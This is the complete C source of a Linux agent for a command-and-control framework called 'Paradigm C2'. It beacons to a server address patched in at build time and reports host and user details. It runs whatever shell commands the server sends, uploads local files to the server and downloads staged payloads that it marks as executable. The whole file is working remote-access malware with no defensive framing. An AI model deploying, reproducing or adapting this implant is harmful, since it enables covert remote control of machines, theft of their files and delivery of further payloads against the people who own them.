/**
 * Paradigm C2 — Native Linux Agent
 *
 * Implements the full agent protocol (register, checkin, inwards, outwards)
 * using raw POSIX sockets for HTTP transport. No external dependencies.
 *
 * Compile:
 *   gcc -O2 -s -o agent_linux agent_linux.c
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <time.h>
#include <pwd.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <netdb.h>
#include <arpa/inet.h>

/* ═══════════════════════════════════════════════════════════════════
   CONFIG — patched at generation time by Python
   ═══════════════════════════════════════════════════════════════════ */

#define TRANSPORT_HTTP 0
#define TRANSPORT_SMB  1

#pragma pack(push, 1)
typedef struct {
    char         marker[16];   /* "PARADIGM_CFG_V1\0" */
    unsigned int transport;    /* 0=HTTP, 1=SMB (ignored on Linux) */
    unsigned int sleep_ms;     /* milliseconds */
    char         url[512];     /* "http://IP:PORT" */
} paradigm_config_t;
#pragma pack(pop)

static paradigm_config_t g_config = {
    "PARADIGM_CFG_V1",
    0,
    2000,
    "http://255.255.255.255:65535"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
    "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"
};

static char     g_agent_id[64]  = {0};
static char     g_hostname[256] = {0};
static char     g_username[256] = {0};
static char     g_domain[256]   = {0};
static pid_t    g_pid           = 0;
static unsigned int g_sleep_ms  = 2000;

/* Parsed URL components */
static char g_http_host[256] = {0};
static int  g_http_port      = 80;

/* ═══════════════════════════════════════════════════════════════════
   BUFFERS
   ═══════════════════════════════════════════════════════════════════ */

#define BODY_SIZE  (1024 * 64)
#define RESP_SIZE  (1024 * 256)
#define PATH_MAX_L 4096

static char g_body[BODY_SIZE];
static char g_resp[RESP_SIZE];

/* ═══════════════════════════════════════════════════════════════════
   MINIMAL JSON HELPERS
   ═══════════════════════════════════════════════════════════════════ */

static int json_get_str(const char *json, const char *key, char *out, int outlen) {
    char pattern[128];
    snprintf(pattern, sizeof(pattern), "\"%s\"", key);
    const char *p = strstr(json, pattern);
    if (!p) return 0;
    p += strlen(pattern);
    while (*p == ' ' || *p == ':') p++;
    if (*p != '"') return 0;
    p++;
    int i = 0;
    while (*p && *p != '"' && i < outlen - 1) {
        if (*p == '\\' && *(p+1)) { p++; }
        out[i++] = *p++;
    }
    out[i] = '\0';
    return 1;
}

static int json_get_int(const char *json, const char *key) {
    char pattern[128];
    snprintf(pattern, sizeof(pattern), "\"%s\"", key);
    const char *p = strstr(json, pattern);
    if (!p) return -1;
    p += strlen(pattern);
    while (*p == ' ' || *p == ':') p++;
    return atoi(p);
}

static void json_escape(const char *in, char *out, int outlen) {
    int j = 0;
    for (int i = 0; in[i] && j < outlen - 2; i++) {
        char c = in[i];
        if (c == '"' || c == '\\') {
            if (j + 2 >= outlen) break;
            out[j++] = '\\'; out[j++] = c;
        } else if (c == '\n') {
            if (j + 2 >= outlen) break;
            out[j++] = '\\'; out[j++] = 'n';
        } else if (c == '\r') {
            if (j + 2 >= outlen) break;
            out[j++] = '\\'; out[j++] = 'r';
        } else if (c == '\t') {
            if (j + 2 >= outlen) break;
            out[j++] = '\\'; out[j++] = 't';
        } else if ((unsigned char)c < 0x20) {
            /* skip other control chars */
        } else {
            out[j++] = c;
        }
    }
    out[j] = '\0';
}

/* ═══════════════════════════════════════════════════════════════════
   BASE64 ENCODER (for file uploads)
   ═══════════════════════════════════════════════════════════════════ */

static const char b64_table[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static char *base64_encode(const unsigned char *data, size_t len, size_t *out_len) {
    size_t olen = 4 * ((len + 2) / 3);
    char *out = (char *)malloc(olen + 1);
    if (!out) return NULL;
    size_t i, j;
    for (i = 0, j = 0; i + 2 < len; i += 3, j += 4) {
        unsigned int v = ((unsigned int)data[i] << 16) |
                         ((unsigned int)data[i+1] << 8) |
                         data[i+2];
        out[j]   = b64_table[(v >> 18) & 0x3F];
        out[j+1] = b64_table[(v >> 12) & 0x3F];
        out[j+2] = b64_table[(v >>  6) & 0x3F];
        out[j+3] = b64_table[v & 0x3F];
    }
    if (i < len) {
        unsigned int v = (unsigned int)data[i] << 16;
        if (i + 1 < len) v |= (unsigned int)data[i+1] << 8;
        out[j]   = b64_table[(v >> 18) & 0x3F];
        out[j+1] = b64_table[(v >> 12) & 0x3F];
        out[j+2] = (i + 1 < len) ? b64_table[(v >> 6) & 0x3F] : '=';
        out[j+3] = '=';
        j += 4;
    }
    out[j] = '\0';
    if (out_len) *out_len = j;
    return out;
}

/* ═══════════════════════════════════════════════════════════════════
   HTTP TRANSPORT (raw POSIX sockets)
   ═══════════════════════════════════════════════════════════════════ */

static int http_parse_url(void) {
    char *url = g_config.url;
    /* skip http:// */
    char *host_start = url;
    if (strncmp(url, "http://", 7) == 0)
        host_start = url + 7;
    else if (strncmp(url, "https://", 8) == 0)
        host_start = url + 8;

    char *colon = strrchr(host_start, ':');
    if (colon) {
        int hlen = (int)(colon - host_start);
        if (hlen > 255) hlen = 255;
        memcpy(g_http_host, host_start, hlen);
        g_http_host[hlen] = '\0';
        g_http_port = atoi(colon + 1);
        /* strip trailing slash/path from port */
        char *slash = strchr(colon + 1, '/');
        if (slash) {
            char portbuf[16] = {0};
            int plen = (int)(slash - (colon + 1));
            if (plen > 15) plen = 15;
            memcpy(portbuf, colon + 1, plen);
            g_http_port = atoi(portbuf);
        }
    } else {
        /* no port specified */
        char *slash = strchr(host_start, '/');
        if (slash) {
            int hlen = (int)(slash - host_start);
            if (hlen > 255) hlen = 255;
            memcpy(g_http_host, host_start, hlen);
            g_http_host[hlen] = '\0';
        } else {
            strncpy(g_http_host, host_start, 255);
        }
        g_http_port = 80;
    }
    /* Remove trailing slash from host */
    int hl = (int)strlen(g_http_host);
    if (hl > 0 && g_http_host[hl-1] == '/') g_http_host[hl-1] = '\0';
    return g_http_host[0] != '\0';
}

static int tcp_connect(void) {
    struct addrinfo hints, *res, *rp;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;

    char portstr[16];
    snprintf(portstr, sizeof(portstr), "%d", g_http_port);

    int err = getaddrinfo(g_http_host, portstr, &hints, &res);
    if (err != 0) return -1;

    int fd = -1;
    for (rp = res; rp; rp = rp->ai_next) {
        fd = socket(rp->ai_family, rp->ai_socktype, rp->ai_protocol);
        if (fd < 0) continue;
        if (connect(fd, rp->ai_addr, rp->ai_addrlen) == 0) {
            /* Set read timeout to avoid indefinite hangs */
            struct timeval tv = { .tv_sec = 15 };
            setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
            break;
        }
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);
    return fd;
}

/* Read all available data from fd into buf, up to bufsize-1.
   Stops after headers + Content-Length body or connection close. */
static int sock_read_all(int fd, char *buf, int bufsize) {
    int total = 0;
    while (total < bufsize - 1) {
        int n = read(fd, buf + total, bufsize - 1 - total);
        if (n <= 0) break;
        total += n;
    }
    buf[total] = '\0';
    return total;
}

/* Send HTTP request, return body length. -1 on error.
   Parses out status code and skips headers. */
static int http_request(const char *method, const char *path,
                        const char *body, int body_len,
                        char *resp, int resp_size, int *status_code) {
    int fd = tcp_connect();
    if (fd < 0) return -1;

    /* Build request */
    char hdr[2048];
    int hlen;
    if (body && body_len > 0) {
        hlen = snprintf(hdr, sizeof(hdr),
            "%s %s HTTP/1.0\r\n"
            "Host: %s:%d\r\n"
            "Content-Type: application/json\r\n"
            "Content-Length: %d\r\n"
            "Connection: close\r\n"
            "\r\n",
            method, path, g_http_host, g_http_port, body_len);
    } else {
        hlen = snprintf(hdr, sizeof(hdr),
            "%s %s HTTP/1.0\r\n"
            "Host: %s:%d\r\n"
            "Connection: close\r\n"
            "\r\n",
            method, path, g_http_host, g_http_port);
    }

    /* Send header */
    int sent = 0;
    while (sent < hlen) {
        int n = write(fd, hdr + sent, hlen - sent);
        if (n <= 0) { close(fd); return -1; }
        sent += n;
    }
    /* Send body */
    if (body && body_len > 0) {
        sent = 0;
        while (sent < body_len) {
            int n = write(fd, body + sent, body_len - sent);
            if (n <= 0) { close(fd); return -1; }
            sent += n;
        }
    }

    /* Read full response */
    static char raw[RESP_SIZE + 4096];
    int rawlen = sock_read_all(fd, raw, sizeof(raw));
    close(fd);
    if (rawlen <= 0) return -1;

    /* Parse status code from "HTTP/1.x NNN" */
    if (status_code) {
        *status_code = 0;
        char *sp = strchr(raw, ' ');
        if (sp) *status_code = atoi(sp + 1);
    }

    /* Find end of headers */
    char *body_start = strstr(raw, "\r\n\r\n");
    if (!body_start) {
        body_start = strstr(raw, "\n\n");
        if (body_start) body_start += 2;
    } else {
        body_start += 4;
    }
    if (!body_start) return 0;

    int blen = rawlen - (int)(body_start - raw);
    if (blen < 0) blen = 0;
    if (blen >= resp_size) blen = resp_size - 1;
    memcpy(resp, body_start, blen);
    resp[blen] = '\0';
    return blen;
}

static int http_post(const char *path, const char *body,
                     char *resp, int resp_size, int *sc) {
    return http_request("POST", path, body,
                        body ? (int)strlen(body) : 0, resp, resp_size, sc);
}

static int http_get(const char *path, char *resp, int resp_size, int *sc) {
    return http_request("GET", path, NULL, 0, resp, resp_size, sc);
}

/* ═══════════════════════════════════════════════════════════════════
   COMMAND EXECUTION
   ═══════════════════════════════════════════════════════════════════ */

static int exec_cmd(const char *cmd, char *output, int outsize) {
    int pipefd[2];
    if (pipe(pipefd) < 0) {
        snprintf(output, outsize, "pipe() failed: %s", strerror(errno));
        return 0;
    }

    pid_t child = fork();
    if (child < 0) {
        close(pipefd[0]); close(pipefd[1]);
        snprintf(output, outsize, "fork() failed: %s", strerror(errno));
        return 0;
    }

    if (child == 0) {
        /* Child process */
        close(pipefd[0]);
        dup2(pipefd[1], STDOUT_FILENO);
        dup2(pipefd[1], STDERR_FILENO);
        close(pipefd[1]);
        execl("/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }

    /* Parent */
    close(pipefd[1]);

    int total = 0;
    while (total < outsize - 1) {
        int n = read(pipefd[0], output + total, outsize - 1 - total);
        if (n <= 0) break;
        total += n;
    }
    output[total] = '\0';
    close(pipefd[0]);

    /* Wait for child with timeout (30 seconds = 300 * 100ms) */
    int status = 0;
    int waited = 0;
    while (waited < 300) {
        pid_t w = waitpid(child, &status, WNOHANG);
        if (w == child) break;
        if (w < 0) break;
        usleep(100000); /* 100ms */
        waited++;
    }
    if (waited >= 300) {
        kill(child, SIGKILL);
        waitpid(child, &status, 0);
    }

    if (WIFEXITED(status))
        return (WEXITSTATUS(status) == 0) ? 1 : 0;
    return 0;
}

/* ═══════════════════════════════════════════════════════════════════
   AGENT PROTOCOL
   ═══════════════════════════════════════════════════════════════════ */

static void gather_info(void) {
    gethostname(g_hostname, sizeof(g_hostname));
    g_hostname[sizeof(g_hostname)-1] = '\0';

    struct passwd *pw = getpwuid(getuid());
    if (pw && pw->pw_name)
        strncpy(g_username, pw->pw_name, sizeof(g_username)-1);
    else {
        char *u = getenv("USER");
        if (u) strncpy(g_username, u, sizeof(g_username)-1);
        else   strncpy(g_username, "unknown", sizeof(g_username)-1);
    }

    /* Domain: read short hostname from /etc/hostname as domain hint */
    g_domain[0] = '\0';

    g_pid = getpid();
    g_sleep_ms = g_config.sleep_ms;
}

static int agent_register(void) {
    const char *arch = (sizeof(void*) == 8) ? "x64" : "x86";
    char esc_hostname[512], esc_username[512], esc_domain[512];
    json_escape(g_hostname, esc_hostname, sizeof(esc_hostname));
    json_escape(g_username, esc_username, sizeof(esc_username));
    json_escape(g_domain, esc_domain, sizeof(esc_domain));

    snprintf(g_body, sizeof(g_body),
        "{\"hostname\":\"%s\",\"username\":\"%s\",\"domain\":\"%s\","
        "\"pid\":%d,\"arch\":\"%s\",\"os\":\"linux\","
        "\"proc\":\"native\",\"sleep\":%d}",
        esc_hostname, esc_username, esc_domain,
        (int)g_pid, arch,
        (int)(g_sleep_ms / 1000));

    int sc = 0;
    int r = http_post("/register", g_body, g_resp, RESP_SIZE, &sc);
    if (r <= 0) return 0;
    return json_get_str(g_resp, "id", g_agent_id, sizeof(g_agent_id));
}

static void agent_checkin(void) {
    char cwd[PATH_MAX_L] = {0};
    char cwd_esc[PATH_MAX_L * 2] = {0};
    if (!getcwd(cwd, sizeof(cwd))) cwd[0] = '\0';
    json_escape(cwd, cwd_esc, sizeof(cwd_esc));
    const char *arch = (sizeof(void*) == 8) ? "x64" : "x86";
    char esc_hostname[512], esc_username[512], esc_domain[512];
    json_escape(g_hostname, esc_hostname, sizeof(esc_hostname));
    json_escape(g_username, esc_username, sizeof(esc_username));
    json_escape(g_domain, esc_domain, sizeof(esc_domain));

    snprintf(g_body, sizeof(g_body),
        "{\"id\":\"%s\",\"hostname\":\"%s\",\"username\":\"%s\","
        "\"domain\":\"%s\",\"pid\":%d,\"cwd\":\"%s\","
        "\"arch\":\"%s\",\"os\":\"linux\",\"proc\":\"native\","
        "\"sleep\":%d}",
        g_agent_id, esc_hostname, esc_username, esc_domain,
        (int)g_pid, cwd_esc, arch,
        (int)(g_sleep_ms / 1000));

    int sc = 0;
    http_post("/checkin", g_body, g_resp, RESP_SIZE, &sc);

    if (strstr(g_resp, "re-register")) {
        g_agent_id[0] = '\0';
    }
}

static void agent_post_result(const char *jid, int ok, const char *result) {
    char cwd[PATH_MAX_L] = {0};
    char cwd_esc[PATH_MAX_L * 2] = {0};
    if (!getcwd(cwd, sizeof(cwd))) cwd[0] = '\0';
    json_escape(cwd, cwd_esc, sizeof(cwd_esc));

    static char escaped[RESP_SIZE];
    json_escape(result, escaped, sizeof(escaped));

    int needed = (int)strlen(escaped) + (int)strlen(cwd_esc) + 512;
    char *body = (char *)malloc(needed);
    if (!body) return;
    snprintf(body, needed,
        "{\"id\":\"%s\",\"ok\":%s,\"result\":\"%s\",\"cwd\":\"%s\"}",
        jid, ok ? "true" : "false", escaped, cwd_esc);

    int sc = 0;
    http_post("/outwards", body, g_resp, RESP_SIZE, &sc);
    free(body);
}

static void handle_upload(const char *path, const char *jid) {
    FILE *fp = fopen(path, "rb");
    if (!fp) {
        agent_post_result(jid, 0, "Failed to open file");
        return;
    }
    fseek(fp, 0, SEEK_END);
    long filesize = ftell(fp);
    fseek(fp, 0, SEEK_SET);
    if (filesize < 0 || filesize > 50 * 1024 * 1024) {
        fclose(fp);
        agent_post_result(jid, 0, "File too large or unreadable");
        return;
    }
    unsigned char *fbuf = (unsigned char *)malloc(filesize);
    if (!fbuf) { fclose(fp); agent_post_result(jid, 0, "malloc failed"); return; }
    size_t rd = fread(fbuf, 1, filesize, fp);
    fclose(fp);

    size_t b64len;
    char *b64 = base64_encode(fbuf, rd, &b64len);
    free(fbuf);
    if (!b64) { agent_post_result(jid, 0, "base64 encode failed"); return; }

    /* Extract basename */
    const char *bname = strrchr(path, '/');
    bname = bname ? bname + 1 : path;

    int bodylen = (int)b64len + 256;
    char *ubody = (char *)malloc(bodylen);
    if (!ubody) { free(b64); agent_post_result(jid, 0, "malloc failed"); return; }
    snprintf(ubody, bodylen, "{\"filename\":\"%s\",\"content\":\"%s\"}", bname, b64);
    free(b64);

    int sc = 0;
    http_post("/upload", ubody, g_resp, RESP_SIZE, &sc);
    free(ubody);

    char msg[512];
    snprintf(msg, sizeof(msg), "Uploaded: %s (%lu bytes)", path, (unsigned long)rd);
    agent_post_result(jid, 1, msg);
}

static void handle_fetch(const char *stage_id, const char *dest, const char *jid) {
    char path[512];
    snprintf(path, sizeof(path), "/staged/%s", stage_id);

    int sc = 0;
    int r = http_get(path, g_resp, RESP_SIZE, &sc);
    if (r <= 0 || sc != 200) {
        agent_post_result(jid, 0, "Failed to fetch staged file");
        return;
    }
    FILE *fp = fopen(dest, "wb");
    if (!fp) {
        agent_post_result(jid, 0, "Failed to create output file");
        return;
    }
    fwrite(g_resp, 1, r, fp);
    fclose(fp);
    /* Make executable */
    chmod(dest, 0755);

    char msg[512];
    snprintf(msg, sizeof(msg), "Saved: %s", dest);
    agent_post_result(jid, 1, msg);
}

/* ═══════════════════════════════════════════════════════════════════
   MAIN LOOP
   ═══════════════════════════════════════════════════════════════════ */

static void msleep(unsigned int ms) {
    struct timespec ts;
    ts.tv_sec  = ms / 1000;
    ts.tv_nsec = (ms % 1000) * 1000000L;
    nanosleep(&ts, NULL);
}

int main(void) {
    /* Ignore SIGPIPE so broken connections don't kill us */
    signal(SIGPIPE, SIG_IGN);

    gather_info();

    if (!http_parse_url()) return 1;

    /* Register with retry */
    int fail_count = 0;
    int max_fails = 5;

    while (!g_agent_id[0]) {
        if (agent_register()) break;
        fail_count++;
        if (fail_count >= max_fails) return 1;
        msleep(g_sleep_ms);
    }

    /* Main poll loop */
    fail_count = 0;
    while (1) {
        agent_checkin();

        /* Re-register if needed */
        if (!g_agent_id[0]) {
            while (!g_agent_id[0]) {
                if (agent_register()) break;
                msleep(g_sleep_ms);
            }
            continue;
        }

        /* Poll for work */
        char poll_path[256];
        snprintf(poll_path, sizeof(poll_path), "/inwards?id=%s", g_agent_id);
        int sc = 0;
        int r = http_get(poll_path, g_resp, RESP_SIZE, &sc);

        if (r <= 0 || sc == 204) {
            fail_count = (r < 0) ? fail_count + 1 : 0;
            if (fail_count >= max_fails) break;
            msleep(g_sleep_ms);
            continue;
        }
        fail_count = 0;

        /* Check for re-register action */
        char action[64] = {0};
        json_get_str(g_resp, "action", action, sizeof(action));
        if (strcmp(action, "re-register") == 0) {
            g_agent_id[0] = '\0';
            msleep(g_sleep_ms);
            continue;
        }

        /* Parse job */
        char jid[64] = {0};
        char op[4096] = {0};
        json_get_str(g_resp, "id", jid, sizeof(jid));
        json_get_str(g_resp, "op", op, sizeof(op));

        if (!jid[0] || !op[0]) {
            msleep(g_sleep_ms);
            continue;
        }

        /* --- Built-in ops --- */

        /* __sleep__ N */
        if (strncmp(op, "__sleep__ ", 10) == 0) {
            int secs = atoi(op + 10);
            if (secs > 0) {
                g_sleep_ms = (unsigned int)(secs * 1000);
                char msg[128];
                snprintf(msg, sizeof(msg), "Sleep set to %d seconds", secs);
                agent_post_result(jid, 1, msg);
            } else {
                agent_post_result(jid, 0, "Invalid sleep value");
            }
            continue;
        }

        /* __kill__ */
        if (strcmp(op, "__kill__") == 0) {
            agent_post_result(jid, 1, "Agent terminated");
            _exit(0);
        }

        /* __upload__ <path> */
        if (strncmp(op, "__upload__ ", 11) == 0) {
            char filepath[PATH_MAX_L];
            strncpy(filepath, op + 11, PATH_MAX_L - 1);
            filepath[PATH_MAX_L - 1] = '\0';
            /* Trim quotes */
            int flen = (int)strlen(filepath);
            if (flen > 1 && (filepath[0] == '\'' || filepath[0] == '"')) {
                memmove(filepath, filepath + 1, flen);
                flen = (int)strlen(filepath);
                if (flen > 0 && (filepath[flen-1] == '\'' || filepath[flen-1] == '"'))
                    filepath[flen-1] = '\0';
            }
            handle_upload(filepath, jid);
            continue;
        }

        /* __fetch__ <stage_id> <dest_path> */
        if (strncmp(op, "__fetch__ ", 10) == 0) {
            char sid[64] = {0}, dest[PATH_MAX_L] = {0};
            const char *p = op + 10;
            int i = 0;
            while (*p && *p != ' ' && i < 63) sid[i++] = *p++;
            sid[i] = '\0';
            while (*p == ' ') p++;
            strncpy(dest, p, PATH_MAX_L - 1);
            /* Trim quotes */
            int dlen = (int)strlen(dest);
            if (dlen > 1 && (dest[0] == '\'' || dest[0] == '"')) {
                memmove(dest, dest + 1, dlen);
                dlen = (int)strlen(dest);
                if (dlen > 0 && (dest[dlen-1] == '\'' || dest[dlen-1] == '"'))
                    dest[dlen-1] = '\0';
            }
            handle_fetch(sid, dest, jid);
            continue;
        }

        /* __cd__ <path> */
        if (strncmp(op, "__cd__ ", 7) == 0) {
            char target[PATH_MAX_L];
            strncpy(target, op + 7, PATH_MAX_L - 1);
            target[PATH_MAX_L - 1] = '\0';
            /* Trim quotes */
            int tlen = (int)strlen(target);
            if (tlen > 1 && (target[0] == '\'' || target[0] == '"')) {
                memmove(target, target + 1, tlen);
                tlen = (int)strlen(target);
                if (tlen > 0 && (target[tlen-1] == '\'' || target[tlen-1] == '"'))
                    target[tlen-1] = '\0';
            }
            if (chdir(target) == 0) {
                char cwd[PATH_MAX_L];
                if (getcwd(cwd, sizeof(cwd)))
                    agent_post_result(jid, 1, cwd);
                else
                    agent_post_result(jid, 1, target);
            } else {
                agent_post_result(jid, 0, "Failed to change directory");
            }
            continue;
        }

        /* --- Default: execute command --- */
        static char cmd_output[RESP_SIZE];
        int ok = exec_cmd(op, cmd_output, sizeof(cmd_output));
        agent_post_result(jid, ok, cmd_output);

        usleep(100000); /* 100ms delay between jobs */
    }

    return 0;
}
